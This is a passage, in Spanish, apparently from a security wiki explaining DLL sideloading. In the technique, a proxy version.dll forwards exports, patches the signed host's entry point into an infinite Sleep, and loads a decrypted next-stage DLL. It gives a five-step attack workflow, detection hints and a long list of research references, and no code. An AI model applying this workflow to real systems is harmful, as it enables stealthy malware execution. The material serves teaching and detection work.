- Deja un EXE de confianza junto a una DLL maliciosa que usa el nombre de dependencia esperado, como `version.dll`.
- La DLL maliciosa **hace de proxy para todas las exportaciones esperadas** y las redirige a la DLL real del sistema (por ejemplo, `%SystemRoot%\\System32\\version.dll`), de modo que la resolución de importaciones sigue funcionando y el proceso anfitrión continúa operativo.
- Después de cargarse, la DLL maliciosa **parchea el punto de entrada del host** para que el hilo principal entre en un bucle infinito de `Sleep`, en vez de salir o ejecutar rutas de código que terminarían el proceso.
- Un hilo nuevo realiza el trabajo malicioso real: descifra el nombre o la ruta de la DLL de la siguiente fase (RC4/XOR son métodos habituales) y luego la inicia con `LoadLibrary`.

Por qué es importante
- El proxy normal de DLL preserva la compatibilidad de las API, pero no garantiza que el host siga activo el tiempo suficiente para las fases posteriores.
- Poner el hilo principal en `Sleep(INFINITE)` es una forma sencilla de mantener residente el proceso firmado mientras el cargador realiza el descifrado, la preparación o el arranque de red en un hilo de trabajo.
- Buscar únicamente un `DllMain` sospechoso no permite detectar este patrón si el comportamiento interesante se produce después de parchear el punto de entrada del proceso anfitrión y de iniciar un hilo secundario.

Flujo de trabajo mínimo
1. Copia el EXE anfitrión firmado y determina qué DLL carga desde el directorio local.
2. Crea una DLL proxy que exporte las mismas funciones y las reenvíe a la DLL legítima.
3. En `DllMain(DLL_PROCESS_ATTACH)`, crea un hilo de trabajo.
4. Desde ese hilo, parchea el punto de entrada del proceso anfitrión o la rutina de inicio del hilo principal para que entre en un bucle con `Sleep`.
5. Descifra el nombre/configuración de la DLL de la siguiente etapa y llama a `LoadLibrary` o carga manualmente el payload en memoria.

Pistas para la defensa
- Procesos firmados que cargan `version.dll` u otras bibliotecas comunes similares desde su propio directorio de aplicación en lugar de `System32`.
- Parches en la memoria en el punto de entrada del proceso poco después de cargar la imagen, en especial saltos/llamadas redirigidos a `Sleep`/`SleepEx`.
- Hilos creados por una DLL proxy que llaman inmediatamente a `LoadLibrary` para cargar una segunda DLL con un nombre descifrado.
- DLL proxy que exportan todas las funciones y se colocan junto a ejecutables de proveedores en directorios de preparación con permisos de escritura, como `ProgramData`, `%TEMP%` o rutas de archivos comprimidos descomprimidos.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Red Canary – Análisis de inteligencia: enero de 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729: escalada de privilegios mediante TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store: TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: secuestro de DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Secuestro de DLL en Windows. Ejemplo sencillo en C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore despliega nuevo malware dirigido contra Europa](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: cuando el secuestro de DLL se encuentra con los asistentes de Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [Prueba de concepto – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Process Monitor de Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Dobles digitales: anatomía de las campañas de suplantación en evolución que distribuyen Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Intereses convergentes: análisis de grupos de amenazas que tienen como objetivo a un gobierno del Sudeste Asiático](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Dentro de Ink Dragon: revelación de la red de retransmisión y del funcionamiento interno de una operación ofensiva sigilosa](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – La puerta trasera Chrysalis: análisis en profundidad del conjunto de herramientas de Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno: cadena de ZipSlip → secuestro de DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Seguimiento de las campañas de espionaje de 2026 de la APT iraní Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – elemento `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – elemento `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – elemento `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – elemento `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – elemento `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – elemento `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Rápido y furioso: operaciones de Nimbus Manticore durante el conflicto iraní](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Acciones de tareas](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 apunta a gobiernos e infraestructuras críticas del Sudeste Asiático](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Reconstrucción y detección del secuestro del orden de búsqueda de DLL de Windows con Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Creación de bibliotecas nativas con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Exportaciones nativas con Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Orden de búsqueda de bibliotecas de vínculos dinámicos](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Formato PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Descubrimiento de una variante de SectopRAT integrada en software legítimo](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – El robo de LIGHTSHOW (primera parte)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operación FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Framework de carga .NET basado en XAML NetamLoader](https://securelist.com/netamloader/121676)
- [36] [Investigación de ESET: SlippyNunchucks secuestra el mecanismo de promoción de marca de Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Unidad 42: QUIC y Covert: novedosos RAT basados en HTTP/3 dirigidos a gobiernos del sudeste asiático](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
